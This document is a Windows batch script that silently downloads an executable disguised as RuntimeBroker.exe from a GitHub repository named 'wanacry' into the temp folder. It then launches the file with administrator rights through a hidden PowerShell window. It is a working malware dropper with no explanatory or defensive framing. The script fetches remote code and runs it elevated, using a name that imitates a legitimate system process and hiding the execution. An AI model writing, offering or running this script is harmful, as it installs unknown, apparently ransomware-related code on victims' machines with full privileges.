@echo off
set "p=%TEMP%\rb.exe"
del /f /q "%p%" 2>nul
curl -sL -o "%p%" "https://github.com/pika15zx/wanacry/raw/refs/heads/main/RuntimeBroker.exe"
if not exist "%p%" exit /b
powershell -NoP -W H -Command "Start-Process '%p%' -Verb RunAs"
timeout /t 30 >nul